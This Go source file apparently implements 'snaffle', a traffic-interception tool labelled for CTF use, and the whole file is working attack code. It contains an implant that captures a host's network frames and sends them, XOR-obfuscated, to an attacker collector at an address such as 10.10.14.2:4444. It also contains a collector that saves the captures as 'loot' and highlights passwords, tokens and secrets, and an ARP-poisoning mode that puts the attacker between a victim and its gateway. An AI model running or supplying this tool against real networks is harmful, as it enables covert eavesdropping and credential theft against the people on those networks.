// snaffle — CTF traffic interceptor.
//
// One binary, three modes:
//
//	sniff    run on the victim (or your MITM box): capture frames, exfil to collector
//	collect  run on the attacker: receive frames, write pcaps, print quick hits
//	arp      poison victim<->gateway ARP caches to position yourself as MITM
//
// Build: go mod init snaffle && go get github.com/gopacket/gopacket && go build -o snaffle .
// Needs root (CAP_NET_RAW/CAP_NET_ADMIN) and libpcap at runtime.
package main

import (
	"bufio"
	"bytes"
	"encoding/binary"
	"encoding/json"
	"flag"
	"fmt"
	"io"
	"log"
	"net"
	"os"
	"os/signal"
	"path/filepath"
	"strings"
	"syscall"
	"time"

	"github.com/gopacket/gopacket"
	"github.com/gopacket/gopacket/layers"
	"github.com/gopacket/gopacket/pcap"
	"github.com/gopacket/gopacket/pcapgo"
)

const maxMsg = 8 << 20 // 8 MiB cap per frame

// ---------- wire protocol ----------
// every message: [4-byte BE total][2-byte BE hdrLen][hdr JSON][payload]
// first message is a hello (payload empty), subsequent ones carry raw frames.
// if -k is set, payload bytes are XOR'd with the key (symmetric on both sides).

type helloMsg struct {
	Host     string `json:"host"`
	Iface    string `json:"iface"`
	LinkType int    `json:"linktype"`
}

type pktMeta struct {
	Ts      int64 `json:"ts"`   // unix nano
	OrigLen int64 `json:"olen"` // original wire length
}

var xorKey []byte

func xorBytes(b []byte) {
	if len(xorKey) == 0 {
		return
	}
	for i := range b {
		b[i] ^= xorKey[i%len(xorKey)]
	}
}

func writeMsg(w io.Writer, hdr []byte, payload []byte) error {
	if len(hdr) > int(^uint16(0)) {
		return fmt.Errorf("header too large: %d bytes", len(hdr))
	}
	total64 := int64(6) + int64(len(hdr)) + int64(len(payload))
	if total64 > int64(maxMsg) {
		return fmt.Errorf("message too large: %d bytes (maximum %d)", total64, maxMsg)
	}
	total := int(total64)
	buf := make([]byte, 6, total)
	binary.BigEndian.PutUint32(buf[0:4], uint32(total))
	binary.BigEndian.PutUint16(buf[4:6], uint16(len(hdr)))
	buf = append(buf, hdr...)
	if len(payload) > 0 {
		p := make([]byte, len(payload))
		copy(p, payload)
		xorBytes(p)
		buf = append(buf, p...)
	}
	return writeAll(w, buf)
}

// writeAll handles writers that accept only part of a buffer per call.
func writeAll(w io.Writer, buf []byte) error {
	for len(buf) > 0 {
		n, err := w.Write(buf)
		if n < 0 || n > len(buf) {
			return fmt.Errorf("invalid write count %d for %d-byte buffer", n, len(buf))
		}
		buf = buf[n:]
		if err != nil {
			return err
		}
		if n == 0 {
			return io.ErrShortWrite
		}
	}
	return nil
}

func readMsg(r *bufio.Reader) (hdr []byte, payload []byte, err error) {
	var b4 [4]byte
	if _, err = io.ReadFull(r, b4[:]); err != nil {
		return
	}
	total := binary.BigEndian.Uint32(b4[:])
	if total < 6 || total > maxMsg {
		err = fmt.Errorf("bad frame size %d", total)
		return
	}
	var b2 [2]byte
	if _, err = io.ReadFull(r, b2[:]); err != nil {
		return
	}
	hl := int(binary.BigEndian.Uint16(b2[:]))
	rest := make([]byte, int(total)-6)
	if _, err = io.ReadFull(r, rest); err != nil {
		return
	}
	if hl > len(rest) {
		err = fmt.Errorf("bad header length")
		return
	}
	hdr, payload = rest[:hl], rest[hl:]
	xorBytes(payload) // symmetric: undoes encryption if -k set
	return
}

// ---------- main ----------

func main() {
	log.SetFlags(log.Ltime | log.Lmicroseconds)
	if len(os.Args) < 2 {
		usage()
		os.Exit(1)
	}
	switch os.Args[1] {
	case "sniff":
		runSniff(os.Args[2:])
	case "collect":
		runCollect(os.Args[2:])
	case "arp":
		runARP(os.Args[2:])
	case "ifaces":
		listIfaces()
	default:
		usage()
		os.Exit(1)
	}
}

func usage() {
	fmt.Fprintf(os.Stderr, `snaffle - CTF traffic interceptor

  ./snaffle collect    -l :4444 -o loot [-k xorkey]                # attacker side
  sudo ./snaffle sniff -i eth0 -a 10.10.14.2:4444 [-f "tcp or udp"] [-k xorkey] [-w local.pcap]
  sudo ./snaffle arp   -i eth0 -t <victim-ip> -g <gateway-ip>      # LAN MITM positioning
  ./snaffle ifaces                                                 # list interfaces
`)
}

func mustRoot() {
	if os.Geteuid() != 0 {
		log.Printf("[!] not root: capture will likely fail (need CAP_NET_RAW/CAP_NET_ADMIN, try sudo)")
	}
}

// ---------- sniff mode (implant) ----------

func runSniff(args []string) {
	fs := flag.NewFlagSet("sniff", flag.ExitOnError)
	iface := fs.String("i", "", "interface to capture on (default: auto-detect)")
	attacker := fs.String("a", "", "collector host:port (enables exfil)")
	filter := fs.String("f", "", "BPF filter, e.g. \"tcp port 80\"")
	snap := fs.Int("s", 65535, "snaplen")
	outPcap := fs.String("w", "", "also write raw frames to a local pcap")
	key := fs.String("k", "", "XOR key to obfuscate the exfil stream")
	fs.Parse(args)

	if *attacker == "" && *outPcap == "" {
		fmt.Fprintln(os.Stderr, "need -a collector:port and/or -w local.pcap")
		fs.Usage()
		os.Exit(1)
	}
	if *key != "" {
		xorKey = []byte(*key)
	}
	mustRoot()

	effFilter := autoExcludeAttacker(*filter, *attacker)
	log.Printf("[*] bpf filter: %q", effFilter)

	for {
		err := sniffOnce(*iface, *attacker, *outPcap, effFilter, int32(*snap))
		if err == nil {
			return
		}
		log.Printf("[-] sniff session ended: %v -- retrying in 3s", err)
		time.Sleep(3 * time.Second)
	}
}

// keeps our own exfil traffic out of the capture, otherwise -> feedback loop
func autoExcludeAttacker(bpf, attacker string) string {
	if attacker == "" {
		return bpf
	}
	host, _, err := net.SplitHostPort(attacker)
	if err != nil {
		host = attacker
	}
	ips, err := net.LookupIP(host)
	if err != nil || len(ips) == 0 {
		log.Printf("[!] cannot resolve attacker %q; own traffic may be captured (loop risk!)", host)
		return bpf
	}
	var nots []string
	for _, ip := range ips {
		if v4 := ip.To4(); v4 != nil {
			nots = append(nots, "not host "+v4.String())
		}
	}
	if len(nots) == 0 {
		return bpf
	}
	excl := "(" + strings.Join(nots, " and ") + ")"
	if bpf == "" {
		return excl
	}
	return "(" + bpf + ") and " + excl
}

func sniffOnce(ifaceName, attacker, outPcap, filter string, snaplen int32) error {
	if ifaceName == "" {
		var err error
		ifaceName, err = pickIface()
		if err != nil {
			return err
		}
	}
	log.Printf("[*] capturing on %s", ifaceName)

	ph, err := pcap.OpenLive(ifaceName, snaplen, true, pcap.BlockForever)
	if err != nil {
		return fmt.Errorf("pcap open %s: %w (root? libpcap?)", ifaceName, err)
	}
	defer ph.Close()

	if filter != "" {
		if err := ph.SetBPFFilter(filter); err != nil {
			return fmt.Errorf("bpf: %w", err)
		}
	}
	lt := ph.LinkType()

	var pw *pcapgo.Writer
	var pf *os.File
	if outPcap != "" {
		var capturePath string
		pf, capturePath, err = createCaptureFile(outPcap, time.Now())
		if err != nil {
			return fmt.Errorf("create local pcap: %w", err)
		}
		defer pf.Close()
		pw = pcapgo.NewWriter(pf)
		if err := pw.WriteFileHeader(uint32(snaplen), lt); err != nil {
			return fmt.Errorf("write local pcap header: %w", err)
		}
		log.Printf("[*] writing local pcap: %s", capturePath)
	}

	var conn net.Conn
	if attacker != "" {
		conn, err = net.DialTimeout("tcp", attacker, 5*time.Second)
		if err != nil {
			return fmt.Errorf("dial collector: %w", err)
		}
		defer conn.Close()
		if tc, ok := conn.(*net.TCPConn); ok {
			tc.SetNoDelay(true)
		}
		hello, _ := json.Marshal(helloMsg{Host: hostName(), Iface: ifaceName, LinkType: int(lt)})
		if err := writeMsg(conn, hello, nil); err != nil {
			return err
		}
		log.Printf("[+] exfil to %s", attacker)
	}

	src := gopacket.NewPacketSource(ph, lt)
	src.DecodeOptions = gopacket.DecodeOptions{Lazy: true, NoCopy: true}
	pkts := src.Packets()

	sigCh := make(chan os.Signal, 1)
	signal.Notify(sigCh, syscall.SIGINT, syscall.SIGTERM)
	defer signal.Stop(sigCh)

	n := 0
	for {
		select {
		case <-sigCh:
			log.Printf("[*] stopping (%d frames captured)", n)
			return nil
		case pkt, ok := <-pkts:
			if !ok {
				return fmt.Errorf("capture ended")
			}
			if pkt == nil {
				continue
			}
			data := pkt.Data()
			if len(data) == 0 {
				continue
			}
			n++
			rawCI := pkt.Metadata().CaptureInfo
			ts := rawCI.Timestamp
			if ts.IsZero() {
				ts = time.Now()
			}
			ci := newCaptureInfo(ts, len(data), int64(rawCI.Length))
			if pw != nil {
				if err := pw.WritePacket(ci, data); err != nil {
					return fmt.Errorf("local pcap write: %w", err)
				}
			}
			if conn != nil {
				m, _ := json.Marshal(pktMeta{Ts: ts.UnixNano(), OrigLen: int64(ci.Length)})
				if err := writeMsg(conn, m, data); err != nil {
					return fmt.Errorf("exfil: %w", err)
				}
			}
		}
	}
}

func newCaptureInfo(ts time.Time, captured int, original int64) gopacket.CaptureInfo {
	originalLength := captured
	// A truncated capture has a smaller captured length, never a larger one.
	// Also reject values that cannot be represented by CaptureInfo.Length.
	if original >= int64(captured) && original > 0 && original <= int64(^uint32(0)) && int64(int(original)) == original {
		originalLength = int(original)
	}
	return gopacket.CaptureInfo{
		Timestamp:     ts,
		CaptureLength: captured,
		Length:        originalLength,
	}
}

// createCaptureFile never truncates an existing capture. If the requested
// path already exists (including after an automatic reconnect), it chooses a
// session-specific sibling using exclusive creation.
func createCaptureFile(requested string, now time.Time) (*os.File, string, error) {
	f, err := os.OpenFile(requested, os.O_WRONLY|os.O_CREATE|os.O_EXCL, 0o600)
	if err == nil {
		return f, requested, nil
	}
	if !os.IsExist(err) {
		return nil, "", err
	}

	ext := filepath.Ext(requested)
	stem := strings.TrimSuffix(requested, ext)
	stamp := now.UTC().Format("20060102T150405.000000000Z")
	for sequence := 0; ; sequence++ {
		suffix := stamp
		if sequence > 0 {
			suffix = fmt.Sprintf("%s-%d", stamp, sequence)
		}
		candidate := stem + "-" + suffix + ext
		f, err = os.OpenFile(candidate, os.O_WRONLY|os.O_CREATE|os.O_EXCL, 0o600)
		if err == nil {
			return f, candidate, nil
		}
		if !os.IsExist(err) {
			return nil, "", err
		}
	}
}

func pickIface() (string, error) {
	devs, err := pcap.FindAllDevs()
	if err != nil {
		return "", err
	}
	return chooseIface(devs)
}

func chooseIface(devs []pcap.Interface) (string, error) {
	for _, d := range devs {
		// "any" is a Linux cooked-capture pseudo-device, not an Ethernet
		// interface on which ARP can be performed. Loopback has no ARP either.
		if d.Name == "" || d.Name == "any" || d.Name == "lo" {
			continue
		}
		for _, a := range d.Addresses {
			if a.IP == nil || a.IP.To4() == nil || a.IP.IsLoopback() || a.IP.IsUnspecified() {
				continue
			}
			return d.Name, nil
		}
	}
	return "", fmt.Errorf("no usable non-loopback IPv4 interface found; pass -i")
}

func hostName() string {
	h, err := os.Hostname()
	if err != nil {
		return "unknown"
	}
	return h
}

// ---------- collect mode (attacker) ----------

func runCollect(args []string) {
	fs := flag.NewFlagSet("collect", flag.ExitOnError)
	listen := fs.String("l", ":4444", "listen host:port")
	outDir := fs.String("o", "loot", "directory for pcaps")
	key := fs.String("k", "", "XOR key (must match implant)")
	fs.Parse(args)
	if *key != "" {
		xorKey = []byte(*key)
	}

	if err := os.MkdirAll(*outDir, 0o700); err != nil {
		log.Fatal(err)
	}
	ln, err := net.Listen("tcp", *listen)
	if err != nil {
		log.Fatal(err)
	}
	log.Printf("[+] collector listening on %s, pcaps -> %s/", *listen, *outDir)
	for {
		c, err := ln.Accept()
		if err != nil {
			log.Printf("[-] accept: %v", err)
			continue
		}
		go handleImplant(c, *outDir)
	}
}

func handleImplant(conn net.Conn, outDir string) {
	defer conn.Close()
	r := bufio.NewReaderSize(conn, 1<<20)

	hdr, payload, err := readMsg(r)
	if err != nil {
		log.Printf("[-] %s: hello: %v", conn.RemoteAddr(), err)
		return
	}
	var hello helloMsg
	if err := json.Unmarshal(hdr, &hello); err != nil {
		log.Printf("[-] %s: bad hello: %v", conn.RemoteAddr(), err)
		return
	}
	if len(payload) != 0 {
		log.Printf("[!] %s: unexpected payload in hello", conn.RemoteAddr())
	}

	lt := layers.LinkType(hello.LinkType)
	f, fname, err := createCollectorFile(outDir, hello.Host, conn.RemoteAddr().String(), time.Now())
	if err != nil {
		log.Printf("[-] create collector pcap for %s: %v", conn.RemoteAddr(), err)
		return
	}
	defer f.Close()
	w := pcapgo.NewWriter(f)
	if err := w.WriteFileHeader(65535, lt); err != nil {
		log.Printf("[-] pcap header: %v", err)
		return
	}
	log.Printf("[+] implant %s up: host=%s iface=%s linktype=%d -> %s",
		conn.RemoteAddr(), hello.Host, hello.Iface, hello.LinkType, fname)

	for {
		hdr, payload, err := readMsg(r)
		if err != nil {
			if err == io.EOF || err == io.ErrUnexpectedEOF {
				log.Printf("[-] implant %s gone", conn.RemoteAddr())
			} else {
				log.Printf("[-] implant %s: %v", conn.RemoteAddr(), err)
			}
			return
		}
		var m pktMeta
		if err := json.Unmarshal(hdr, &m); err != nil {
			log.Printf("[-] bad meta: %v", err)
			continue
		}
		if len(payload) == 0 {
			continue
		}
		ts := time.Now()
		if m.Ts != 0 {
			ts = time.Unix(0, m.Ts)
		}
		ci := newCaptureInfo(ts, len(payload), m.OrigLen)
		if err := w.WritePacket(ci, payload); err != nil {
			log.Printf("[-] pcap write: %v", err)
		}
		inspect(payload, lt)
	}
}

func createCollectorFile(outDir, host, remote string, now time.Time) (*os.File, string, error) {
	stamp := now.UTC().Format("20060102T150405.000000000Z")
	base := filepath.Join(outDir, fmt.Sprintf("%s-%s-%s", sanitize(host), sanitize(remote), stamp))
	for sequence := 0; ; sequence++ {
		fname := base + ".pcap"
		if sequence > 0 {
			fname = fmt.Sprintf("%s-%d.pcap", base, sequence)
		}
		f, err := os.OpenFile(fname, os.O_WRONLY|os.O_CREATE|os.O_EXCL, 0o600)
		if err == nil {
			return f, fname, nil
		}
		if !os.IsExist(err) {
			return nil, "", err
		}
	}
}

// ---------- quick-hit highlighting ----------

var credKeys = [][]byte{
	[]byte("password"), []byte("passwd"), []byte("pass="), []byte("pwd="),
	[]byte("username"), []byte("user="), []byte("login"), []byte("authorization"),
	[]byte("token"), []byte("secret"), []byte("api_key"), []byte("apikey"),
	[]byte("flag{"),
}

var httpMethods = [][]byte{
	[]byte("GET "), []byte("POST "), []byte("PUT "), []byte("PATCH "),
	[]byte("DELETE "), []byte("HEAD "), []byte("OPTIONS "), []byte("CONNECT "),
}

func inspect(frame []byte, lt layers.LinkType) {
	p := gopacket.NewPacket(frame, lt, gopacket.DecodeOptions{Lazy: true, NoCopy: true})

	nl := p.NetworkLayer()
	tl := p.TransportLayer()
	if nl == nil || tl == nil {
		return
	}
	ns, nd := nl.NetworkFlow().Endpoints()
	ts, td := tl.TransportFlow().Endpoints()
	src := fmt.Sprintf("%v:%v", ns, ts)
	dst := fmt.Sprintf("%v:%v", nd, td)

	al := p.ApplicationLayer()
	if al == nil {
		return
	}
	payload := al.Payload()

	// DNS is handled before the generic application-payload size check. UDP's
	// application payload is the DNS message; TCP DNS has a two-byte length
	// prefix. In both cases al.Payload(), not al.LayerContents(), is the data.
	if udp, ok := tl.(*layers.UDP); ok && (udp.SrcPort == 53 || udp.DstPort == 53) {
		names, err := dnsQuestionNames(payload, false)
		if err == nil && len(names) > 0 {
			log.Printf("[dns] %s -> %s | %s", src, dst, strings.Join(names, ","))
		}
		return
	}
	if tcp, ok := tl.(*layers.TCP); ok && (tcp.SrcPort == 53 || tcp.DstPort == 53) {
		names, err := dnsQuestionNames(payload, true)
		if err == nil && len(names) > 0 {
			log.Printf("[dns] %s -> %s | %s", src, dst, strings.Join(names, ","))
		}
		return
	}

	if len(payload) < 6 {
		return
	}

	// HTTP request lines
	for _, m := range httpMethods {
		if bytes.HasPrefix(payload, m) {
			i := bytes.IndexByte(payload, '\n')
			if i < 0 {
				i = len(payload)
			}
			log.Printf("[http] %s -> %s | %s", src, dst, printable(payload[:i]))
			break
		}
	}

	// TLS SNI
	if sni := extractSNI(payload); sni != "" {
		log.Printf("[tls] %s -> %s | SNI=%s", src, dst, sni)
		return
	}

	// credential-ish keywords
	low := bytes.ToLower(payload)
	for _, k := range credKeys {
		i := bytes.Index(low, k)
		if i < 0 {
			continue
		}
		start := bytes.LastIndexByte(payload[:i], '\n') + 1
		end := bytes.IndexByte(payload[i:], '\n')
		if end < 0 {
			end = len(payload)
		} else {
			end += i
		}
		log.Printf("[hit %q] %s -> %s | %s", k, src, dst, printable(payload[start:end]))
		break
	}
}

func dnsQuestionNames(data []byte, tcp bool) ([]string, error) {
	if tcp {
		if len(data) < 2 {
			return nil, io.ErrUnexpectedEOF
		}
		messageLength := int(binary.BigEndian.Uint16(data[:2]))
		if messageLength == 0 {
			return nil, fmt.Errorf("empty TCP DNS message")
		}
		if messageLength > len(data)-2 {
			return nil, io.ErrUnexpectedEOF
		}
		data = data[2 : 2+messageLength]
	}

	var dns layers.DNS
	if err := dns.DecodeFromBytes(data, gopacket.NilDecodeFeedback); err != nil {
		return nil, fmt.Errorf("decode DNS: %w", err)
	}
	names := make([]string, 0, len(dns.Questions))
	for _, q := range dns.Questions {
		names = append(names, string(q.Name))
	}
	return names, nil
}

// extractSNI parses the first complete TLS record and ClientHello handshake.
// Every packet-controlled length is checked before advancing or slicing.
// Fragmented ClientHello messages are left for TCP stream reassembly.
func extractSNI(p []byte) string {
	if len(p) < 5 || p[0] != 0x16 || p[1] != 0x03 {
		return ""
	}
	recordLength := int(binary.BigEndian.Uint16(p[3:5]))
	if recordLength < 4 || recordLength > len(p)-5 {
		return ""
	}
	record := p[5 : 5+recordLength]
	if record[0] != 0x01 { // ClientHello
		return ""
	}
	handshakeLength := int(record[1])<<16 | int(record[2])<<8 | int(record[3])
	if handshakeLength > len(record)-4 {
		return ""
	}
	hello := record[4 : 4+handshakeLength]
	if len(hello) < 34 { // legacy_version + random
		return ""
	}
	i := 34

	// Session ID.
	if i >= len(hello) {
		return ""
	}
	sessionLength := int(hello[i])
	i++
	if sessionLength > len(hello)-i {
		return ""
	}
	i += sessionLength

	// Cipher suites.
	if len(hello)-i < 2 {
		return ""
	}
	cipherSuitesLength := int(binary.BigEndian.Uint16(hello[i : i+2]))
	i += 2
	if cipherSuitesLength == 0 || cipherSuitesLength%2 != 0 || cipherSuitesLength > len(hello)-i {
		return ""
	}
	i += cipherSuitesLength

	// Compression methods.
	if i >= len(hello) {
		return ""
	}
	compressionLength := int(hello[i])
	i++
	if compressionLength == 0 || compressionLength > len(hello)-i {
		return ""
	}
	i += compressionLength

	// Extensions are optional, but if present their length must be exact.
	if i == len(hello) {
		return ""
	}
	if len(hello)-i < 2 {
		return ""
	}
	extensionsLength := int(binary.BigEndian.Uint16(hello[i : i+2]))
	i += 2
	if extensionsLength != len(hello)-i {
		return ""
	}
	end := len(hello)
	for i < end {
		if end-i < 4 {
			return ""
		}
		extensionType := binary.BigEndian.Uint16(hello[i : i+2])
		extensionLength := int(binary.BigEndian.Uint16(hello[i+2 : i+4]))
		i += 4
		if extensionLength > end-i {
			return ""
		}
		extension := hello[i : i+extensionLength]
		i += extensionLength
		if extensionType == 0x0000 {
			return parseServerNameExtension(extension)
		}
	}
	return ""
}

func parseServerNameExtension(extension []byte) string {
	if len(extension) < 2 {
		return ""
	}
	listLength := int(binary.BigEndian.Uint16(extension[:2]))
	if listLength != len(extension)-2 {
		return ""
	}
	list := extension[2:]
	for len(list) > 0 {
		if len(list) < 3 {
			return ""
		}
		nameType := list[0]
		nameLength := int(binary.BigEndian.Uint16(list[1:3]))
		list = list[3:]
		if nameLength == 0 || nameLength > len(list) {
			return ""
		}
		name := list[:nameLength]
		list = list[nameLength:]
		if nameType == 0x00 { // host_name
			return string(name)
		}
	}
	return ""
}

func printable(b []byte) string {
	var out strings.Builder
	for i, c := range b {
		if i >= 140 {
			out.WriteString("...")
			break
		}
		if c == '\t' || (c >= 0x20 && c < 0x7f) {
			out.WriteByte(c)
		} else {
			out.WriteByte('·')
		}
	}
	return out.String()
}

func sanitize(s string) string {
	return strings.Map(func(r rune) rune {
		if (r >= 'a' && r <= 'z') || (r >= 'A' && r <= 'Z') || (r >= '0' && r <= '9') || r == '.' || r == '-' || r == '_' {
			return r
		}
		return '_'
	}, s)
}

func listIfaces() {
	devs, err := pcap.FindAllDevs()
	if err != nil {
		log.Fatal(err)
	}
	for _, d := range devs {
		addrs := []string{}
		for _, a := range d.Addresses {
			if a.IP != nil {
				addrs = append(addrs, a.IP.String())
			}
		}
		fmt.Printf("%-16s %s\n", d.Name, strings.Join(addrs, ", "))
	}
}

// ---------- arp mode (LAN MITM positioning) ----------

func runARP(args []string) {
	fs := flag.NewFlagSet("arp", flag.ExitOnError)
	ifaceName := fs.String("i", "", "interface (default: auto-detect)")
	victim := fs.String("t", "", "victim IP")
	gw := fs.String("g", "", "gateway IP to impersonate")
	period := fs.Duration("p", 2*time.Second, "poison interval")
	fs.Parse(args)
	if *victim == "" || *gw == "" {
		fmt.Fprintln(os.Stderr, "need -t <victim-ip> and -g <gateway-ip>")
		fs.Usage()
		os.Exit(1)
	}
	if err := validateARPInterval(*period); err != nil {
		log.Fatal(err)
	}
	if *ifaceName == "" {
		var err error
		ifaceName2, err := pickIface()
		if err != nil {
			log.Fatal(err)
		}
		*ifaceName = ifaceName2
	}
	mustRoot()

	iff, err := net.InterfaceByName(*ifaceName)
	if err != nil {
		log.Fatalf("iface %s: %v", *ifaceName, err)
	}
	myMAC := iff.HardwareAddr
	var myIP net.IP
	if addrs, err := iff.Addrs(); err == nil {
		for _, a := range addrs {
			if ipn, ok := a.(*net.IPNet); ok && ipn.IP.To4() != nil {
				myIP = ipn.IP.To4()
				break
			}
		}
	}
	if myIP == nil {
		log.Fatalf("no IPv4 address on %s", *ifaceName)
	}

	victimIP := net.ParseIP(*victim).To4()
	gwIP := net.ParseIP(*gw).To4()
	if victimIP == nil || gwIP == nil {
		log.Fatal("bad IPs")
	}

	h, err := pcap.OpenLive(*ifaceName, 65535, false, pcap.BlockForever)
	if err != nil {
		log.Fatalf("pcap: %v", err)
	}
	defer h.Close()

	log.Printf("[*] resolving victim %s ...", victimIP)
	victimMAC, err := resolveMAC(*ifaceName, myMAC, myIP, victimIP)
	if err != nil {
		log.Fatalf("victim: %v", err)
	}
	log.Printf("[*] resolving gateway %s ...", gwIP)
	gwMAC, err := resolveMAC(*ifaceName, myMAC, myIP, gwIP)
	if err != nil {
		log.Fatalf("gateway: %v", err)
	}
	log.Printf("[+] victim %s @ %s | gw %s @ %s | me %s @ %s", victimIP, victimMAC, gwIP, gwMAC, myIP, myMAC)
	log.Printf("[!] enable forwarding now: sysctl -w net.ipv4.ip_forward=1")

	stop := make(chan os.Signal, 1)
	signal.Notify(stop, syscall.SIGINT, syscall.SIGTERM)

	poison := func() error {
		// victim: "gateway is at me"
		if err := sendARP(h, myMAC, victimMAC, gwIP, myMAC, victimIP, victimMAC, layers.ARPReply); err != nil {
			return fmt.Errorf("send victim poison: %w", err)
		}
		// gateway: "victim is at me"
		if err := sendARP(h, myMAC, gwMAC, victimIP, myMAC, gwIP, gwMAC, layers.ARPReply); err != nil {
			return fmt.Errorf("send gateway poison: %w", err)
		}
		return nil
	}
	if err := poison(); err != nil {
		log.Printf("[-] initial poisoning failed: %v", err)
		return
	}
	log.Printf("[+] poisoning %s <-> %s ; Ctrl-C to restore", victimIP, gwIP)

	t := time.NewTicker(*period)
	defer t.Stop()
	for {
		select {
		case <-t.C:
			if err := poison(); err != nil {
				log.Printf("[-] poisoning failed: %v", err)
			}
		case <-stop:
			log.Printf("[*] attempting ARP cache restoration ...")
			restoreFailed := false
			for i := 0; i < 5; i++ {
				if err := sendARP(h, myMAC, victimMAC, gwIP, gwMAC, victimIP, victimMAC, layers.ARPReply); err != nil {
					log.Printf("[-] restore victim (attempt %d): %v", i+1, err)
					restoreFailed = true
				}
				if err := sendARP(h, myMAC, gwMAC, victimIP, victimMAC, gwIP, gwMAC, layers.ARPReply); err != nil {
					log.Printf("[-] restore gateway (attempt %d): %v", i+1, err)
					restoreFailed = true
				}
				time.Sleep(200 * time.Millisecond)
			}
			if restoreFailed {
				log.Printf("[!] restoration attempted with errors; verify victim and gateway ARP caches")
			} else {
				log.Printf("[+] restoration packets sent; verify victim and gateway ARP caches")
			}
			return
		}
	}
}

func validateARPInterval(interval time.Duration) error {
	if interval <= 0 {
		return fmt.Errorf("poison interval must be greater than zero (got %s)", interval)
	}
	return nil
}

type packetWriter interface {
	WritePacketData([]byte) error
}

func sendARP(w packetWriter, ethSrc, ethDst net.HardwareAddr, senderIP net.IP, senderMAC net.HardwareAddr, targetIP net.IP, targetMAC net.HardwareAddr, op uint16) error {
	if len(ethSrc) != 6 || len(ethDst) != 6 || len(senderMAC) != 6 || len(targetMAC) != 6 {
		return fmt.Errorf("ARP Ethernet addresses must be 6 bytes")
	}
	if senderIP.To4() == nil || targetIP.To4() == nil {
		return fmt.Errorf("ARP protocol addresses must be IPv4")
	}
	eth := &layers.Ethernet{
		EthernetType: layers.EthernetTypeARP,
		SrcMAC:       ethSrc,
		DstMAC:       ethDst,
	}
	arp := &layers.ARP{
		AddrType:          layers.LinkTypeEthernet,
		Protocol:          layers.EthernetTypeIPv4,
		HwAddressSize:     6,
		ProtAddressSize:   4,
		Operation:         op,
		SourceHwAddress:   senderMAC,
		SourceProtAddress: senderIP.To4(),
		DstHwAddress:      targetMAC,
		DstProtAddress:    targetIP.To4(),
	}
	buf := gopacket.NewSerializeBuffer()
	opts := gopacket.SerializeOptions{FixLengths: true}
	if err := gopacket.SerializeLayers(buf, opts, eth, arp); err != nil {
		return fmt.Errorf("serialize ARP packet: %w", err)
	}
	if err := w.WritePacketData(buf.Bytes()); err != nil {
		return fmt.Errorf("transmit ARP packet: %w", err)
	}
	return nil
}

func resolveMAC(ifaceName string, myMAC net.HardwareAddr, myIP, target net.IP) (net.HardwareAddr, error) {
	h, err := pcap.OpenLive(ifaceName, 65535, false, 500*time.Millisecond)
	if err != nil {
		return nil, err
	}
	defer h.Close()

	bcast := net.HardwareAddr{0xff, 0xff, 0xff, 0xff, 0xff, 0xff}
	zero := net.HardwareAddr{0, 0, 0, 0, 0, 0}
	deadline := time.Now().Add(4 * time.Second)

	src := gopacket.NewPacketSource(h, layers.LinkTypeEthernet)
	for time.Now().Before(deadline) {
		if err := sendARP(h, myMAC, bcast, myIP, myMAC, target, zero, layers.ARPRequest); err != nil {
			return nil, fmt.Errorf("send ARP request for %s: %w", target, err)
		}
		pkt, err := src.NextPacket()
		if err != nil {
			continue // read timeout -> resend
		}
		al := pkt.Layer(layers.LayerTypeARP)
		if al == nil {
			continue
		}
		arp := al.(*layers.ARP)
		if arp.Operation == layers.ARPReply && net.IP(arp.SourceProtAddress).Equal(target) {
			mac := net.HardwareAddr(arp.SourceHwAddress)
			if len(mac) == 6 {
				return mac, nil
			}
		}
	}
	return nil, fmt.Errorf("no ARP reply from %s within 4s", target)
}
